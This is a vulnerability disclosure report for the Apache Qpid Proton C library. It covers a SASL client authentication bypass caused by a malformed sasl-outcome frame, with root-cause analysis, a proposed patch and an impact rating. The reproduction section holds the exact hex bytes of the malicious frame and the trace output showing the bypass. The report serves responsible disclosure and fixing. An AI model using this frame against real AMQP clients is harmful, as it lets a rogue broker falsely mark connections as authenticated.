# Apache Qpid Proton: client authentication-state bypass via malformed SASL-OUTCOME (`pn_do_outcome`)

**Date:** 2026-12-14
**Target:** Apache Qpid Proton (C library) 0.41.1 and current upstream `main`
**Reporter:** Xinyu.Su — Information Engineering University, Zhengzhou, China (xinyu.su@zut.edu.cn)

---

## 1. Summary

A malicious AMQP broker can make a Qpid Proton **client** mark its transport as authenticated without any successful SASL negotiation. After the client has sent `sasl-init`, the broker replies with a structurally malformed `sasl-outcome` frame whose list contains zero elements. The generated decoder `pn_amqp_decode_sasl_outcome()` writes the default `0` into the outcome argument on failure, but always returns the number of consumed bytes as a `size_t`, so `pn_do_outcome()` cannot detect the failure. Since `PN_SASL_OK == 0`, the code sets `transport->authenticated = true` and advances to `SASL_RECVED_SUCCESS`, after which the client emits an AMQP protocol header and continues the connection.

Unlike CVE-2026-114230, a username **is** present (the client already sent its PLAIN initial response), so an application that only checks `pn_transport_get_user()` will not detect the bypass.

**Status:** Present in the shipped 0.41.1 release and byte-identical on upstream `main` (verified 2026-12-14).

---

## 2. Affected component

| Item | Value |
|---|---|
| Product | Apache Qpid Proton, C library (`libqpid-proton-core`) |
| Tested version | 0.41.1 |
| Upstream `main` | `pn_do_outcome()` and `consume_ubyte()` byte-identical to 0.41.1 |
| Role | SASL **client** (a client application connecting to a broker) |
| Entry point | `pn_transport_input()` → `transport_consume()` → `pn_input_read_sasl()` → `pn_dispatcher_sasl_input()` → `pn_do_outcome()` |
| Fault site | `c/src/sasl/sasl.c:1061-1073` |
| Build | clang, `-fsanitize=address,fuzzer-no-link -g -O1 -fno-omit-frame-pointer -flto=thin` |

---

## 3. Root cause

### 3.1 The handler trusts a decoder that cannot signal failure

```c
/* c/src/sasl/sasl.c:1058-1073 */
  uint8_t outcome;
  pn_bytes_t recv;

  pn_amqp_decode_sasl_outcome(payload, &outcome, &recv);

  sasl->outcome = (pn_sasl_outcome_t) outcome;
  pni_sasl_impl_process_outcome(transport, &recv);

  bool authenticated = sasl->outcome==PN_SASL_OK;   /* 0 == success */
  transport->authenticated = authenticated;
  pnx_sasl_set_desired_state(transport, authenticated ? SASL_RECVED_SUCCESS
                                                      : SASL_RECVED_FAILURE);
```

The decoder return value is ignored; worse, it could not be used even if checked:

```c
/* build/c/src/core/frame_consumers.c:671-689 */
size_t pn_amqp_decode_sasl_outcome(pn_bytes_t bytes, uint8_t* arg0, pn_bytes_t* arg1)
{
    ...
    consume_ubyte(&consumer, arg0);
    consume_binaryornull(&consumer, arg1);
    consume_end_list(&consumer);
    return consumer.position;      /* bytes consumed, not success */
}
```

### 3.2 Failure defaults to the success code

```c
/* c/src/core/consumers.h:354-357 */
static inline bool consume_ubyte(pni_consumer_t* consumer, uint8_t *ubyte) {
  *ubyte = 0;                       /* PN_SASL_OK */
  if (!pni_consumer_readf8(consumer, &type)) return false;
  ...
```

With a list of count 0, `consume_ubyte()` fails after writing `0`; `consume_binaryornull()` likewise writes `{size=0,start=0}`. The decoder still returns 6 (the full body length), and the handler interprets `outcome == 0` as `PN_SASL_OK`.

Probe result on both frames:

```text
bad_outcome.bin  body=6 consumed=6 outcome=0 recv.size=0
good_outcome.bin body=9 consumed=9 outcome=1 recv.size=0
```

### 3.3 Why the CVE-2026-114230 state guard does not help

The 0.41.1 fix for PROTON-2945 added a state check at `sasl.c:1056`:

```c
if (sasl->desired_state != SASL_POSTED_INIT &&
    sasl->desired_state != SASL_POSTED_RESPONSE) return PN_ERR;
```

The attacker lets the ordinary handshake reach `SASL_POSTED_INIT` (the client has already emitted `sasl-init`), so the guard passes. The defect is in decoder result handling after the guard, not in frame-layer dispatch. The Cyrus SASL outcome callback is empty (`cyrus_sasl_process_outcome()` is a no-op), so it cannot correct the forged success.

---

## 4. Reproduction

All three frames are wired verbatim; the first is the server's legitimate mechanisms offer, the second is the malicious outcome.

```text
# sasl-mechanisms, sym8 "PLAIN" (32 bytes incl. SASL protocol header)
414d515003010000 00000018 02 00 0000 005340 c00b01 e00801 a305 504c41494e

# malformed sasl-outcome: list8 size=1, count=0 (14 bytes)
0000000e 02 00 0000 005344 c00100

# control: well-formed code=1 (PN_SASL_AUTH), null response (17 bytes)
00000011 02 00 0000 005344 c00402 5001 40
```

The client transport is configured with `pn_connection_set_user("user")`, `pn_connection_set_password("secret")`, `pn_sasl_allowed_mechs(sasl, "PLAIN")` and `pn_sasl_set_allow_insecure_mechs(sasl, true)`; no server-side role is set.

### Observed state (unfixed 0.41.1)

```text
after mechanisms: authenticated=0 outcome=-1 user=user
TRACE: FRAME: 0 <- @sasl-outcome(68) []
TRACE: FRAME:   -> AMQP
after outcome:    authenticated=1 outcome=0  user=user
```

The client emits its AMQP protocol header immediately after the malformed outcome, i.e. the SASL layer has been bypassed.

### Controlled A/B

| Build | Malformed outcome | Well-formed `code=1` outcome |
|---|---|---|
| 0.41.1 unfixed | `authenticated=1, outcome=0` | `authenticated=0, outcome=1` |
| Minimal guard (see §5) | `authenticated=0, outcome=3 (PN_SASL_PERM)` | `authenticated=0, outcome=1` |

---

## 5. Proposed fix

The generated AMQP decoders should expose success separately from bytes consumed, or at minimum the five `pn_amqp_decode_sasl_*` call sites must validate the frame structure before consuming defaults. A minimal demonstrative guard for `pn_do_outcome()` (verified in the A/B above):

```diff
--- a/c/src/sasl/sasl.c
+++ b/c/src/sasl/sasl.c
@@ -1058,6 +1058,13 @@
   uint8_t outcome;
   pn_bytes_t recv;
 
+  if (payload.size < 7 || payload.start[5] == 0 || payload.start[6] != 0x50) {
+    pnx_sasl_error(transport, "Malformed sasl-outcome", "amqp:decode-error");
+    sasl->outcome = PN_SASL_PERM;
+    pnx_sasl_set_desired_state(transport, SASL_RECVED_FAILURE);
+    return 0;
+  }
   pn_amqp_decode_sasl_outcome(payload, &outcome, &recv);
```

This is a proof of causality, not a complete patch; a production fix should change the decoder contract so that `pn_do_init()`, `pn_do_mechanisms()`, `pn_do_challenge()`, `pn_do_response()` and `pn_do_outcome()` can all reject a failed decode uniformly.

---

## 6. Impact assessment

| Field | Value |
|---|---|
| Title | Qpid Proton client authentication-state bypass via malformed SASL-OUTCOME |
| CWE | **CWE-287** (Improper Authentication) [primary]; **CWE-20** (Improper Input Validation) [secondary] |
| CVSS v3.1 | `AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:L/A:N` = **5.3 MEDIUM** |
| Rationale | A network peer controlling the broker can flip the client's authenticated flag with two ordinary frames; no privileges or user interaction are needed once the client connects. Impact is limited to integrity of the authentication state; no memory corruption or direct confidentiality loss was demonstrated. |
| Affected | Qpid Proton C 0.41.1 and upstream `main` |

Applications that rely on `pn_transport_is_authenticated()` or `pn_sasl_outcome() == PN_SASL_OK` to authorise subsequent AMQP operations are affected. Unlike CVE-2026-114230, `pn_transport_get_user()` returns a username, so that check alone does not detect this bypass.

---

## 7. Deduplication

| Check | Result |
|---|---|
| CVE-2026-114230 / PROTON-2945 | Different root cause (AMQP frames dispatched inside SASL layer) and different affected range (through 0.40.0, fixed in 0.41.1). 0.41.1 contains the state guard; our frame is a genuine `sasl-outcome` that passes it. |
| Upstream `main` (fetched 2026-12-14) | `pn_do_outcome()` byte-identical to 0.41.1; `consume_ubyte()` still writes 0 on failure. |
| Release notes / security advisories | No follow-up advisory covering decoder-default success for SASL-OUTCOME. |
| Earlier R98 finding | Server-side NULL dereference in `pn_do_init()`; different role, different function, different impact. |

---

## 8. Scope and limitations

* All testing was local, against a locally built library on an authorised research host; no external broker was contacted.
* The reproduction uses the Cyrus SASL implementation; the default SASL implementation also exposes `PN_SASL_OK == 0`, but was not separately exercised.
* Only 0.41.1 was executed; the `main` assessment is source comparison.
* No memory-safety violation was observed; the defect is an authentication-state logic error.
